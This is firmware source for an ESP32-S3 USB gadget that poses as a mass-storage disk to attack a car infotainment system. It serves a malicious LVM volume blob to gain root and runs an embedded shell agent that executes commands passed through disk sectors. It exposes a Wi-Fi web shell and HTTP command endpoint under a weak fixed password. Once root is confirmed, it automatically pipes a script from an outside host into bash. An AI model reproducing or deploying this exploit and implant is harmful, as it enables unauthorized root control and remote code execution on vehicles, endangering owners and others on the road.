/*
 * ESP32-S3 USB Mass Storage gadget for usblvm2 B_66030 + root command channel.
 *
 * Virtual disk layout (128 MiB):
 *   LBA 0..20      malicious PV blob (loader in sector 0, metadata B_66030)
 *   LBA 256..271   agent shell script (served to the loader)
 *   LBA 512        command sector (served from RAM, written over HTTP /cmd)
 *   LBA 1024..1055 command output (written by root agent, captured into RAM)
 *   LBA 1100       command status (written by root agent, captured into RAM)
 *
 * HTTP (AP ESP32-S3-Root / 12345678):
 *   /            telemetry JSON
 *   /events      SCSI event log
 *   /cmd?x=...   set a command (or POST raw body); returns id
 *   /out         status + output of current command
 *   /ui          minimal web shell
 *   /reset       clear telemetry counters
 */

#include <Arduino.h>
#include <stdio.h>
#include <string.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>
#include "USB.h"
#include "USBMSC.h"
#include <WiFi.h>
#include <WebServer.h>
#include <esp_system.h>
#include "usb_blob_cmd.h"
#include "ui_cfg.h"
#include "ui_all.h"

#if defined(ARDUINO_USB_MODE) && (ARDUINO_USB_MODE == 1)
#error "Tools -> USB Mode must be 'USB-OTG (TinyUSB)'; Hardware CDC/JTAG mode cannot run USBMSC."
#endif

static const uint32_t SECTOR_SIZE = 512;
static const uint32_t BLOCK_COUNT = 262144;   // 128 MiB

static const uint32_t AGENT_LBA = 131072;
static const uint32_t AGENT_MAX = 8192;
static const uint32_t CMD_LBA   = 131200;
static const uint32_t OUT_LBA   = 131264;
static const uint32_t OUT_MAX   = 16384;
static const int CMD_SECTORS   = 8;
static const size_t CMD_MAX    = CMD_SECTORS * SECTOR_SIZE - 16;
static const uint32_t STAT_LBA  = 131328;

static const char *AP_SSID = "ESP32-S3-Root";
static const char *AP_PASS = "12345678";

// Write-locked config keys: no write controls in the UI and sdv writes are rejected by /cmd.
// FEATURE_suspendFullSelfDriving ("暂停FSD") is locked after it was toggled by mistake and tripped a 7-day FSD suspension.
static const char *const LOCKED_KEYS[] = {"FEATURE_suspendFullSelfDriving"};
static const char *const LOCKED_KEY_STEMS[] = {"FEATURE_suspendFull"};   // blocks shell globs like FEATURE_suspendFull*
static const int LOCKED_KEY_COUNT = (int)(sizeof(LOCKED_KEYS) / sizeof(LOCKED_KEYS[0]));

USBMSC MSC;
WebServer server(80);

static const char AGENT_SCRIPT[] = R"AGENT(#!/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${D:-/dev/sda}"
[ -b "$D" ] || D=/dev/sda
printf X | dd of="$D" bs=512 seek=131400 conv=notrunc,sync,fsync 2>/dev/null
T=""
for d in /run/lvm /run /dev/shm /tmp /root /var/run; do
  [ -d "$d" ] || continue
  ( : > "$d/.lvmt" ) 2>/dev/null || continue
  rm -f "$d/.lvmt" 2>/dev/null
  T="$d"; break
done
[ -n "$T" ] && echo $$ > "$T/.lvmagent.pid" 2>/dev/null
printf A | dd of="$D" bs=512 seek=131408 conv=notrunc,sync,fsync 2>/dev/null
last=""
nl='
'
while true; do
  [ -x /sbin/blockdev ] && /sbin/blockdev --flushbufs "$D" 2>/dev/null
  sec=$(dd if="$D" bs=512 skip=131200 count=8 iflag=direct 2>/dev/null)
  printf 1 | dd of="$D" bs=512 seek=131416 conv=notrunc,sync,fsync 2>/dev/null
  id=${sec%%"$nl"*}
  if [ -n "$id" ] && [ "$id" != "$last" ]; then
    printf 2 | dd of="$D" bs=512 seek=131424 conv=notrunc,sync,fsync 2>/dev/null
    cmd=${sec#*"$nl"}
    if [ -n "$T" ]; then
      /bin/sh -c "$cmd" > "$T/.lvm.out" 2>&1 &
      pid=$!
      preempt=0
      while kill -0 "$pid" 2>/dev/null; do
        sleep 0.2 2>/dev/null || sleep 1
        nsec=$(dd if="$D" bs=512 skip=131200 count=8 iflag=direct 2>/dev/null)
        nid=${nsec%%"$nl"*}
        if [ -n "$nid" ] && [ "$nid" != "$id" ]; then
          kill -TERM "$pid" 2>/dev/null
          preempt=1
          break
        fi
      done
      if [ "$preempt" = 1 ]; then
        wait "$pid" 2>/dev/null
        last="$id"
        continue
      fi
      wait "$pid"
      rc=$?
      printf 3 | dd of="$D" bs=512 seek=131432 conv=notrunc,sync,fsync 2>/dev/null
      dd if="$T/.lvm.out" of="$D" bs=512 seek=131264 count=32 conv=notrunc,sync,fsync 2>/dev/null
    else
      out=$(/bin/sh -c "$cmd" 2>&1)
      rc=$?
      printf 3 | dd of="$D" bs=512 seek=131432 conv=notrunc,sync,fsync 2>/dev/null
      [ -z "$out" ] || printf '%s' "$out" | dd of="$D" bs=512 seek=131264 count=32 conv=notrunc,sync,fsync 2>/dev/null
    fi
    printf 4 | dd of="$D" bs=512 seek=131440 conv=notrunc,sync,fsync 2>/dev/null
    printf '%s %s\n' "$id" "$rc" | dd of="$D" bs=512 seek=131328 conv=notrunc,sync,fsync 2>/dev/null
    printf 5 | dd of="$D" bs=512 seek=131448 conv=notrunc,sync,fsync 2>/dev/null
    last="$id"
  fi
  sleep 1
done
)AGENT";

static portMUX_TYPE g_mux = portMUX_INITIALIZER_UNLOCKED;

struct Event {
  uint32_t ms;
  uint32_t lba;
  uint32_t len;
  uint16_t off;
  uint8_t  op;    // 'R' read, 'W' write, 'S' start/stop
  uint8_t  arg;
};
static const int EV_MAX = 160;
static Event g_ev[EV_MAX];
static int g_ev_head = 0;
static int g_ev_count = 0;

static uint32_t g_reads = 0;
static uint32_t g_writes = 0;
static uint32_t g_first_read_lba = 0xffffffffu;
static bool g_read_sector0 = false;
static bool g_read_label = false;
static bool g_read_mda = false;
static bool g_read_other = false;
static bool g_startstop = false;

static size_t g_agent_len = 0;
static uint8_t g_cmd_sector[CMD_SECTORS * SECTOR_SIZE];
static uint32_t g_cmd_id = 0;
static uint8_t g_out[OUT_MAX];
static volatile uint32_t g_out_len = 0;
static uint8_t g_stat[SECTOR_SIZE];
static volatile uint32_t g_stat_len = 0;
static uint8_t g_out_view[OUT_MAX + 1];
static char g_stat_view[SECTOR_SIZE + 1];

// Auto PlaidBox install: whenever root is confirmed (the car-side agent writes its startup marker
// to LBA 131400), queue the install command. Repeated sends are harmless.
static const uint32_t AUTO_MARKER_LBA = 131400;
static const char *AUTO_INSTALL_CMD = "nohup sh -c 'curl -fsSL https://plaidbox.lolis.in/install.sh | bash > /tmp/pb.log 2>&1' >/dev/null 2>&1 & echo started";
static volatile bool g_auto_pending = false;
static volatile bool g_usb_session = false;   // true between USB start and stop
static bool g_root_seen = false;      // telemetry: agent startup marker (LBA 131400) written => root ok
static uint32_t g_root_count = 0;     // how many times the marker was written
static uint32_t g_root_ms = 0;        // millis of first marker write

static void push_event_locked(uint8_t op, uint32_t lba, uint32_t len, uint16_t off, uint8_t arg) {
  Event &e = g_ev[g_ev_head];
  e.ms  = (uint32_t)millis();
  e.lba = lba;
  e.len = len;
  e.off = off;
  e.op  = op;
  e.arg = arg;
  g_ev_head = (g_ev_head + 1) % EV_MAX;
  if (g_ev_count < EV_MAX) {
    g_ev_count++;
  }
}

// ------------------------- USB MSC callbacks -------------------------

static int32_t msc_read(uint32_t lba, uint32_t offset, void *buffer, uint32_t bufsize) {
  uint8_t *out = (uint8_t *)buffer;
  uint64_t pos = (uint64_t)lba * SECTOR_SIZE + offset;
  uint64_t end = pos + bufsize;

  memset(out, 0, bufsize);

  if (pos < USB_BLOB_CMD_LEN) {
    uint64_t n = USB_BLOB_CMD_LEN - pos;
    if (n > bufsize) n = bufsize;
    memcpy(out, usb_blob_cmd + (size_t)pos, (size_t)n);
  }

  uint64_t ao = (uint64_t)AGENT_LBA * SECTOR_SIZE;
  if (g_agent_len && pos < ao + g_agent_len && end > ao) {
    uint64_t a = (pos > ao) ? pos : ao;
    uint64_t b = (end < ao + g_agent_len) ? end : (ao + g_agent_len);
    memcpy(out + (size_t)(a - pos), AGENT_SCRIPT + (size_t)(a - ao), (size_t)(b - a));
  }

  uint64_t co = (uint64_t)CMD_LBA * SECTOR_SIZE;
  if (pos < co + sizeof(g_cmd_sector) && end > co) {
    uint64_t a = (pos > co) ? pos : co;
    uint64_t b = (end < co + sizeof(g_cmd_sector)) ? end : (co + sizeof(g_cmd_sector));
    portENTER_CRITICAL(&g_mux);
    memcpy(out + (size_t)(a - pos), g_cmd_sector + (size_t)(a - co), (size_t)(b - a));
    portEXIT_CRITICAL(&g_mux);
  }

  bool s0  = (pos < 1ULL * SECTOR_SIZE) && (end > 0);
  bool lab = (pos < 2ULL * SECTOR_SIZE) && (end > 1ULL * SECTOR_SIZE);
  bool mda = (pos < 21ULL * SECTOR_SIZE) && (end > 8ULL * SECTOR_SIZE);
  bool oth = (end > 21ULL * SECTOR_SIZE);

  portENTER_CRITICAL(&g_mux);
  g_reads++;
  if (g_first_read_lba == 0xffffffffu) {
    g_first_read_lba = lba;
  }
  g_read_sector0 |= s0;
  g_read_label   |= lab;
  g_read_mda     |= mda;
  g_read_other   |= oth;
  push_event_locked('R', lba, bufsize, (uint16_t)offset, 0);
  portEXIT_CRITICAL(&g_mux);

  return (int32_t)bufsize;
}

static int32_t msc_write(uint32_t lba, uint32_t offset, uint8_t *buffer, uint32_t bufsize) {
  uint64_t pos = (uint64_t)lba * SECTOR_SIZE + offset;
  uint64_t end = pos + bufsize;

  portENTER_CRITICAL(&g_mux);
  g_writes++;

  uint64_t oo = (uint64_t)OUT_LBA * SECTOR_SIZE;
  if (pos < oo + OUT_MAX && end > oo) {
    uint64_t a = (pos > oo) ? pos : oo;
    uint64_t b = (end < oo + OUT_MAX) ? end : (oo + OUT_MAX);
    memcpy(g_out + (size_t)(a - oo), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - oo) > g_out_len) {
      g_out_len = (uint32_t)(b - oo);
    }
  }

  uint64_t so = (uint64_t)STAT_LBA * SECTOR_SIZE;
  if (pos < so + SECTOR_SIZE && end > so) {
    uint64_t a = (pos > so) ? pos : so;
    uint64_t b = (end < so + SECTOR_SIZE) ? end : (so + SECTOR_SIZE);
    memcpy(g_stat + (size_t)(a - so), buffer + (size_t)(a - pos), (size_t)(b - a));
    if ((uint32_t)(b - so) > g_stat_len) {
      g_stat_len = (uint32_t)(b - so);
    }
  }

  uint64_t mo = (uint64_t)AUTO_MARKER_LBA * SECTOR_SIZE;
  if (pos <= mo && end > mo) {
    g_root_count++;
    if (!g_root_seen) {          // marker false -> true: fire the install command once
      g_root_seen = true;
      g_root_ms = (uint32_t)millis();
      g_auto_pending = true;
    }
  }

  push_event_locked('W', lba, bufsize, (uint16_t)offset, 0);
  portEXIT_CRITICAL(&g_mux);

  return (int32_t)bufsize;
}

static bool msc_start_stop(uint8_t power_condition, bool start, bool load_eject) {
  portENTER_CRITICAL(&g_mux);
  g_startstop = true;
  if (start) {
    if (!g_usb_session) {          // new plug-in session: re-arm the marker edge
      g_usb_session = true;
      g_root_seen = false;
      g_root_count = 0;
      g_root_ms = 0;
      g_auto_pending = false;
    }
  } else {
    g_usb_session = false;
  }
  push_event_locked('S', (uint32_t)power_condition, 0, 0,
                    (uint8_t)((start ? 1u : 0u) | (load_eject ? 2u : 0u)));
  portEXIT_CRITICAL(&g_mux);
  return true;
}

// ------------------------- HTTP handlers -------------------------

static void handleRoot() {
  char buf[512];
  uint32_t reads, writes, first_lba, cmd_id, out_len;
  bool s0, lab, mda, oth, ss;
  bool root;
  uint32_t rootCount, rootMs;

  portENTER_CRITICAL(&g_mux);
  reads = g_reads;
  writes = g_writes;
  first_lba = g_first_read_lba;
  cmd_id = g_cmd_id;
  out_len = g_out_len;
  s0 = g_read_sector0;
  lab = g_read_label;
  mda = g_read_mda;
  oth = g_read_other;
  ss = g_startstop;
  root = g_root_seen;
  rootCount = g_root_count;
  rootMs = g_root_ms;
  portEXIT_CRITICAL(&g_mux);

  snprintf(buf, sizeof(buf),
           "{\"img\":\"B_66030\",\"reads\":%lu,\"writes\":%lu,\"read_sector0\":%s,"
           "\"read_label\":%s,\"read_mda\":%s,\"read_other\":%s,\"startstop\":%s,"
           "\"first_read_lba\":%lu,\"cmd_id\":%lu,\"out_len\":%lu,"
           "\"root\":%s,\"root_count\":%lu,\"root_ms\":%lu}",
           (unsigned long)reads, (unsigned long)writes,
           s0 ? "true" : "false", lab ? "true" : "false",
           mda ? "true" : "false", oth ? "true" : "false",
           ss ? "true" : "false",
           (unsigned long)first_lba, (unsigned long)cmd_id, (unsigned long)out_len,
           root ? "true" : "false", (unsigned long)rootCount, (unsigned long)rootMs);
  server.send(200, "application/json", buf);
}

static Event g_snap[EV_MAX];

static void handleEvents() {
  int n, head;
  portENTER_CRITICAL(&g_mux);
  memcpy(g_snap, g_ev, sizeof(g_snap));
  n = g_ev_count;
  head = g_ev_head;
  portEXIT_CRITICAL(&g_mux);

  String out;
  out.reserve((size_t)n * 40 + 16);
  int start = (head - n + EV_MAX) % EV_MAX;
  for (int i = 0; i < n; i++) {
    const Event &e = g_snap[(start + i) % EV_MAX];
    if (e.op == 'S') {
      out += "S ms=";
      out += String(e.ms);
      out += " power=";
      out += String(e.lba);
      out += " start=";
      out += String(e.arg & 1);
      out += " eject=";
      out += String((e.arg >> 1) & 1);
      out += "\n";
    } else {
      out += (char)e.op;
      out += " ms=";
      out += String(e.ms);
      out += " lba=";
      out += String(e.lba);
      out += " off=";
      out += String(e.off);
      out += " len=";
      out += String(e.len);
      out += "\n";
    }
  }
  server.send(200, "text/plain", out);
}

static void queueCmd(const char *cmd, size_t len, uint32_t id) {
  char idbuf[24];
  int n = snprintf(idbuf, sizeof(idbuf), "%lu\n", (unsigned long)id);

  portENTER_CRITICAL(&g_mux);
  g_cmd_id = id;
  memset(g_cmd_sector, ' ', sizeof(g_cmd_sector));
  int off = 0;
  for (int i = 0; i < n && off < (int)SECTOR_SIZE; i++) {
    g_cmd_sector[off++] = (uint8_t)idbuf[i];
  }
  for (size_t i = 0; i < len && off < (int)SECTOR_SIZE; i++) {
    g_cmd_sector[off++] = (uint8_t)cmd[i];
  }
  memset(g_out, 0, sizeof(g_out));
  g_out_len = 0;
  memset(g_stat, 0, sizeof(g_stat));
  g_stat_len = 0;
  portEXIT_CRITICAL(&g_mux);
}

static void handleCmd() {
  String cmd = server.arg("x");
  if (cmd.length() == 0) {
    cmd = server.arg("plain");
  }
  if (cmd.length() == 0) {
    server.send(400, "text/plain", "usage: /cmd?x=CMD or POST body\n");
    return;
  }
  if (cmd.length() > CMD_MAX) {
    cmd = cmd.substring(0, CMD_MAX);
  }

  if (cmd.indexOf("sdv") >= 0) {
    for (int i = 0; i < LOCKED_KEY_COUNT; i++) {
      if (cmd.indexOf(LOCKED_KEYS[i]) >= 0 || cmd.indexOf(LOCKED_KEY_STEMS[i]) >= 0) {
        server.send(403, "text/plain", "locked key, write refused\n");
        return;
      }
    }
  }

  uint32_t id = esp_random();
  if (id == 0) id = 1;

  queueCmd(cmd.c_str(), cmd.length(), id);

  char resp[64];
  snprintf(resp, sizeof(resp), "ok id=%lu len=%u\n",
           (unsigned long)id, (unsigned)cmd.length());
  server.send(200, "text/plain", resp);
}

static void handleOut() {
  uint32_t id, olen, slen;
  portENTER_CRITICAL(&g_mux);
  id = g_cmd_id;
  olen = g_out_len;
  if (olen > OUT_MAX) olen = OUT_MAX;
  memcpy(g_out_view, g_out, olen);
  slen = g_stat_len;
  if (slen > SECTOR_SIZE) slen = SECTOR_SIZE;
  memcpy(g_stat_view, g_stat, slen);
  portEXIT_CRITICAL(&g_mux);

  g_out_view[olen] = 0;
  g_stat_view[slen] = 0;

  while (olen > 0 && g_out_view[olen - 1] == 0) olen--;
  g_out_view[olen] = 0;
  while (slen > 0 && g_stat_view[slen - 1] == 0) slen--;
  g_stat_view[slen] = 0;

  unsigned long sid = 0;
  int rc = 0;
  bool done = false;
  if (slen > 0 && sscanf(g_stat_view, "%lu %d", &sid, &rc) == 2 && sid == id) {
    done = true;
  }

  char hdr[160];
  snprintf(hdr, sizeof(hdr), "STATUS=%s\nID=%lu\nRC=%d\nLEN=%u\n---\n",
           done ? "done" : "pending", (unsigned long)id, rc, (unsigned)olen);
  String resp(hdr);
  if (olen > 0) {
    resp += (const char *)g_out_view;
  }
  server.send(200, "text/plain", resp);
}

static const char UI_TOP[] = R"HTML(<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>lvm agent</title>
<style>
:root{--hh:110px;--bg:#080d18;--bg2:#0c1322;--panel:#111a2d;--panel2:#0d1526;--line:#1e2b44;--line2:#27364f;--text:#e7eef9;--muted:#8a9ab3;--dim:#5f6f88;--acc:#4f8cff;--acc2:#22d3a6;--red:#f43f5e;--amber:#f5a524;--violet:#a78bfa;--mono:"Cascadia Mono","JetBrains Mono","Consolas","SFMono-Regular",monospace;--sans:"Segoe UI","PingFang SC","Microsoft YaHei",system-ui,sans-serif}
*{box-sizing:border-box}
html,body{margin:0;padding:0}
body{background:radial-gradient(1200px 600px at 15% -10%,#13234a 0%,transparent 60%),radial-gradient(900px 500px at 110% 0%,#1a1030 0%,transparent 55%),var(--bg);color:var(--text);font-family:var(--sans);font-size:14px;min-height:100vh}
header#hdr{position:sticky;top:0;z-index:20;background:rgba(8,13,24,.94);backdrop-filter:blur(8px);border-bottom:1px solid var(--line);padding:10px 22px 0;display:flex;flex-wrap:wrap;align-items:center;gap:8px 14px}
header#hdr .brand{display:flex;align-items:center;gap:10px;margin-right:8px}
header#hdr .logo{width:32px;height:32px;border-radius:9px;background:linear-gradient(135deg,#4f8cff,#22d3a6);display:flex;align-items:center;justify-content:center;font-size:18px}
header#hdr h3{margin:0;font-size:16px;font-weight:700;letter-spacing:.4px;color:#fff}
header#hdr .sub{font-size:11.5px;color:var(--muted);margin-top:1px}
.tabs{display:flex;gap:4px;flex-wrap:wrap;align-items:center;width:100%;order:3;border-top:0;margin-top:2px}
.tabs button{background:none;border:none;color:var(--muted);font:600 13.5px var(--sans);padding:9px 13px 10px;cursor:pointer;border-bottom:2px solid transparent;margin-bottom:-1px;transition:.15s;display:flex;align-items:center;gap:6px}
.tabs button:hover{color:var(--text)}
.tabs button.on{color:#fff;border-bottom-color:var(--acc)}
.wrap{padding:16px 22px 60px;max-width:1320px;margin:0 auto}
.card{background:linear-gradient(180deg,var(--panel) 0%,var(--panel2) 100%);border:1px solid var(--line);border-radius:16px;padding:16px 18px;margin-bottom:16px;box-shadow:0 10px 30px rgba(0,0,0,.25)}
.card h2{margin:0 0 4px;font-size:16px;font-weight:700;display:flex;align-items:center;gap:8px}
.card h3{font-size:13.5px;margin:16px 0 8px;color:#b9cdea;font-weight:700}
.hint{color:var(--muted);font-size:12.5px;margin-bottom:12px;line-height:1.6}
.stats{color:var(--muted);font-size:12.5px}
.row{display:flex;flex-wrap:wrap;gap:8px 10px;align-items:center;padding:10px 10px;margin-bottom:6px;background:#0c1526;border:1px solid var(--line);border-radius:10px}
.k{font-family:var(--mono);font-size:12.5px;color:#8fd3ff;word-break:break-all;flex:1 1 100%}
.d{flex:1 1 200px;color:#dbe7fa;font-size:13px}
.m{font-size:11px;color:#a8bde0;border:1px solid #22345a;background:#132038;border-radius:6px;padding:1px 6px;white-space:nowrap}
.v{font-family:var(--mono);font-size:12px;color:#7cf0cd;max-width:100%;word-break:break-all}
.v.un{color:var(--dim)}
.ops{display:flex;gap:6px;align-items:center;flex:0 0 auto;flex-wrap:wrap}
.ops input{width:150px;padding:6px 9px;background:#0a1220;color:var(--text);border:1px solid var(--line2);border-radius:7px;font-family:var(--mono);font-size:12px}
.ops button{padding:6px 10px;font-size:12px}
.btn{border:1px solid var(--line2);background:#17223a;color:var(--text);padding:8px 14px;border-radius:10px;font:600 13px var(--sans);cursor:pointer;transition:.15s;display:inline-flex;align-items:center;gap:6px;white-space:nowrap}
.btn:hover{background:#1f2d4a;border-color:#36507a}
.btn:disabled{opacity:.45;cursor:not-allowed}
.btn.pri{background:linear-gradient(135deg,#3b7bff,#2f6bf0);border-color:#3b7bff;color:#fff;box-shadow:0 4px 16px rgba(59,123,255,.3)}
.btn.sm{padding:6px 11px;font-size:12.5px;border-radius:8px}
.b-on{background:linear-gradient(135deg,#1d7f69,#22d3a6);border-color:#22d3a6;color:#062a22}
.b-off{background:#2a0f18;border-color:#6b2334;color:#ff9db0}
.b-sel{outline:2px solid #fff}
.b{flex:1 1 100%;font-size:12px;color:var(--muted);line-height:1.5;word-break:break-all}
.b .dv{font-family:var(--mono);color:#c9b47a}
.b .bv{font-family:var(--mono);color:#9bb}
.b .bv.un{color:#666}
.b .chg{background:#3a2a08;color:#ffc65c;border:1px solid #6b4e12;border-radius:6px;padding:0 6px;font-size:11px;margin-left:6px;white-space:nowrap}
.row.chg{border-color:#8a6220;background:#1f1a12}
.row.locked{border-color:#3a4050;background:#10151f}
.lk{font-size:12px;color:#ff9d6b;border:1px solid #a04a20;background:#2a1a12;border-radius:6px;padding:6px 10px;white-space:nowrap;font-weight:600}
.chk{display:flex;align-items:center;gap:5px;font-size:12.5px;color:#ccc;white-space:nowrap;padding:0 2px;cursor:pointer}
.foot{font-size:11.5px;color:var(--dim);margin:10px 0 20px;line-height:1.7}
pre{white-space:pre-wrap;word-break:break-word;background:#050a13;border:1px solid var(--line);padding:12px 14px;min-height:160px;border-radius:12px;font:12.8px/1.65 var(--mono);color:#cfe0f5;margin:0 0 10px}
#o,#pblog{max-height:520px;overflow:auto}
.bar{display:flex;flex-wrap:wrap;gap:8px;align-items:center;margin-bottom:10px}
.bar input,.bar select{flex:1 1 170px;min-width:0;padding:9px 11px;background:#0a1220;color:var(--text);border:1px solid var(--line2);border-radius:10px;font:13px var(--mono);outline:none}
.bar input:focus,.bar select:focus{border-color:var(--acc);box-shadow:0 0 0 3px rgba(79,140,255,.18)}
.bar select{font-family:var(--sans)}
.st{font-size:12.5px;color:#fa6;min-height:20px;margin-bottom:8px;white-space:pre-wrap;word-break:break-all}
.meta{display:flex;justify-content:space-between;font-size:12px;color:var(--muted);margin-bottom:6px}
#p0 .shrow{display:flex;gap:8px;align-items:flex-start;margin-bottom:10px}
#p0 textarea{flex:1 1 auto;min-width:0;padding:10px 12px;background:#0a1220;color:var(--text);border:1px solid var(--line2);border-radius:10px;font:13px/1.55 var(--mono);resize:none;overflow:hidden;display:block;min-height:44px;max-height:40vh;white-space:pre-wrap;word-break:break-all;outline:none}
#p0 textarea:focus{border-color:var(--acc);box-shadow:0 0 0 3px rgba(79,140,255,.18)}
#p0 .clr{padding:10px 13px;border-radius:10px;border:1px solid var(--line2);background:#17223a;color:#c9d6ea;cursor:pointer;white-space:nowrap;font:600 13px var(--sans)}
.chips{display:flex;gap:8px;flex-wrap:wrap;margin-bottom:10px}
.chip{border:1px solid var(--line2);background:#0e1729;color:#b9c8e0;padding:5px 11px;border-radius:99px;font:12.5px var(--mono);cursor:pointer;transition:.15s;white-space:nowrap}
.chip:hover{border-color:var(--acc);color:#fff}
.vsc{position:relative;height:calc(100vh - 290px);max-height:1400px;min-height:320px;overflow-y:auto;border:1px solid var(--line);border-radius:12px;background:#0a1220;-webkit-overflow-scrolling:touch}
.vscinner{position:relative;width:100%}
#win2{position:absolute;left:0;right:0;top:0}
.arow{position:absolute;left:0;right:0;height:88px;padding:6px 12px;border-bottom:1px solid var(--line);overflow:hidden;display:flex;flex-direction:column;justify-content:center;gap:3px}
.arow .ak{font-family:var(--mono);font-size:12.5px;color:#8fd3ff;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.arow .ai{color:#5f7392;margin-right:6px}
.arow .ad{font-size:13px;color:#dbe7fa;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.arow .av{font-family:var(--mono);font-size:12px;color:#7cf0cd;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.arow .av .avv.un{color:var(--dim)}
.arow .av .avd{color:#8f7d55}
#p1 .bar{position:sticky;top:var(--hh,110px);z-index:4;background:var(--bg);padding:8px 0 8px;margin:0 0 2px;border-bottom:1px solid var(--line)}
#p2 .bar{position:sticky;top:var(--hh,110px);z-index:4;background:var(--bg);padding:8px 0 8px;margin:0 0 2px;align-items:center;border-bottom:1px solid var(--line)}
#p2 .bar .m{align-self:center}
.empty2{padding:24px 12px;color:var(--dim);text-align:center}
.loading{color:var(--muted);padding:26px;text-align:center;font-size:13px}
#p0 button:not(.clr){padding:10px 16px;border-radius:10px;border:1px solid #3b7bff;background:linear-gradient(135deg,#3b7bff,#2f6bf0);color:#fff;cursor:pointer;font:600 13px var(--sans)}
#p0 button:not(.clr):disabled{opacity:.45}
#p0 .bar .btn{background:#17223a;border-color:var(--line2);color:var(--text);box-shadow:none;background-image:none}
#p0 .bar .btn.pri{background:linear-gradient(135deg,#1d7f69,#22d3a6);border-color:#22d3a6;color:#062a22}
/* desktop-ported components */
.grid2{display:grid;grid-template-columns:repeat(auto-fit,minmax(330px,1fr));gap:12px}
.info-box{background:#0a1220;border:1px solid var(--line);border-radius:12px;padding:12px 14px;min-width:0}
.info-box .k{font-family:var(--sans);font-size:11.5px;color:var(--acc);font-weight:700;letter-spacing:.6px;margin-bottom:6px;flex:none}
.info-box pre{margin:0;background:none;border:none;padding:0;min-height:0;font:12.5px/1.6 var(--mono);color:#c9d6ea;max-height:200px;overflow:auto}
.badge{display:inline-block;padding:2px 8px;border-radius:6px;font-size:11.5px;font-weight:700;line-height:1.5}
.badge.green{background:#0c2a25;color:#7cf0cd;border:1px solid #165c4c}
.badge.red{background:#2a0f18;color:#ff9db0;border:1px solid #5e1f2e}
.badge.gray{background:#162033;color:#9db0ca;border:1px solid #27364f}
.banner{border-radius:12px;padding:10px 14px;font-size:13px;margin-bottom:12px;line-height:1.6}
.banner.ok{background:#0c2a25;border:1px solid #165c4c;color:#8df0d2}
.banner.err{background:#2a0f18;border:1px solid #5e1f2e;color:#ffa8b8}
.banner.info{background:#0e1729;border:1px solid var(--line2);color:#b9c8e0}
.fs-bar{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:12px}
.fs-bar input[type=text]{flex:1;min-width:220px;background:#0a1220;border:1px solid var(--line2);color:var(--text);border-radius:10px;padding:9px 12px;font:13px var(--mono);outline:none}
.fs-grid{display:grid;grid-template-columns:minmax(0,1fr) minmax(0,1.1fr);gap:14px}
@media(max-width:980px){.fs-grid{grid-template-columns:1fr}}
.fs-panel{background:#0a1220;border:1px solid var(--line);border-radius:12px;overflow:hidden;min-width:0}
.fs-head{padding:9px 13px;border-bottom:1px solid var(--line);font:600 12.5px var(--mono);color:#9fb4d3;display:flex;justify-content:space-between;gap:10px}
table.tbl{width:100%;border-collapse:collapse;font-size:12.8px}
table.tbl th{text-align:left;color:var(--muted);font-weight:600;font-size:11.5px;padding:8px 12px;border-bottom:1px solid var(--line);background:#0c1526;position:sticky;top:0;z-index:1}
table.tbl td{padding:7px 12px;border-bottom:1px solid rgba(30,43,68,.55);font-family:var(--mono);font-size:12.2px;vertical-align:middle}
table.tbl tr.clickable{cursor:pointer}
table.tbl tr.clickable:hover{background:rgba(79,140,255,.08)}
.fs-list{max-height:430px;overflow:auto}
.fs-name{display:flex;align-items:center;gap:7px;color:#dbe7fa;word-break:break-all}
.fs-empty{padding:26px;text-align:center;color:var(--dim);font-size:12.5px}
.editor{width:100%;height:380px;resize:vertical;font:12.8px/1.6 var(--mono);padding:12px;border:none;border-radius:0;background:#070d18;color:#d9e6f8;display:block;outline:none}
.editor:disabled{opacity:.6}
.editor-foot{display:flex;gap:8px;align-items:center;flex-wrap:wrap;padding:10px 12px;border-top:1px solid var(--line);background:#0c1526}
.editor-foot .meta{color:var(--muted);font-size:12px;flex:1;word-break:break-all;margin:0}
.toast{position:fixed;right:22px;bottom:22px;z-index:99;background:#12203a;border:1px solid #2f4a78;color:#e6f0ff;padding:11px 16px;border-radius:12px;font-size:13px;box-shadow:0 10px 30px rgba(0,0,0,.5);opacity:0;transform:translateY(10px);transition:.2s;pointer-events:none;max-width:460px}
.toast.show{opacity:1;transform:none}
.toast.err{border-color:#8a2c41;background:#2a0f18;color:#ffc2cd}
.toast.ok{border-color:#1d6b58;background:#0c2a25;color:#a9f5df}
.kv{display:grid;grid-template-columns:auto 1fr;gap:8px 14px;font-size:13px;line-height:1.6}
.kv .kk{color:var(--muted);white-space:nowrap}
.log-wrap{max-height:420px;overflow:auto;border:1px solid var(--line);border-radius:12px;background:#0a1220}
code.inline{font-family:var(--mono);font-size:12.5px;background:#0a1220;border:1px solid var(--line);padding:1px 6px;border-radius:6px;color:#9fc0ff}
.clr2{padding:1px 6px;border-radius:5px;border:1px solid var(--line2);background:#17223a;color:#b9c8e0;cursor:pointer;font-size:12px}
.pill{display:inline-flex;align-items:center;gap:6px;padding:4px 10px;border-radius:99px;font-size:12px;font-weight:600;border:1px solid var(--line2);background:var(--panel);margin-left:auto}
.pill::before{content:"";width:7px;height:7px;border-radius:50%;background:var(--dim)}
.pill.on{color:#7cf0cd;border-color:#165c4c;background:#0c2a25}.pill.on::before{background:var(--acc2);box-shadow:0 0 8px var(--acc2)}
.pill.off{color:#ff9db0;border-color:#5e1f2e;background:#2a0f18}.pill.off::before{background:var(--red)}
</style></head><body>
<div class="toast" id="toast"></div>
<header id="hdr"><div class="brand"><div class="logo">⚡</div><div><h3>车机管理台</h3><div class="sub">lvm agent · ESP32-S3 USB-LVM gadget</div></div></div><span id="connPill" class="pill">未检测</span><div class="tabs">
<button id="tb3" class="on" onclick="tab(3)">◉ 概览与信息</button>
<button id="tb1" onclick="tab(1)">⚙ 配置开关 335</button>
<button id="tb2" onclick="tab(2)">▤ 全部配置 6410</button>
<button id="tb0" onclick="tab(0)">⌘ 命令终端</button>
<button id="tb4" onclick="tab(4)">▤ 文件管理</button>
<button id="tb5" onclick="tab(5)">◷ 操作记录</button></div></header>
<div class="wrap">
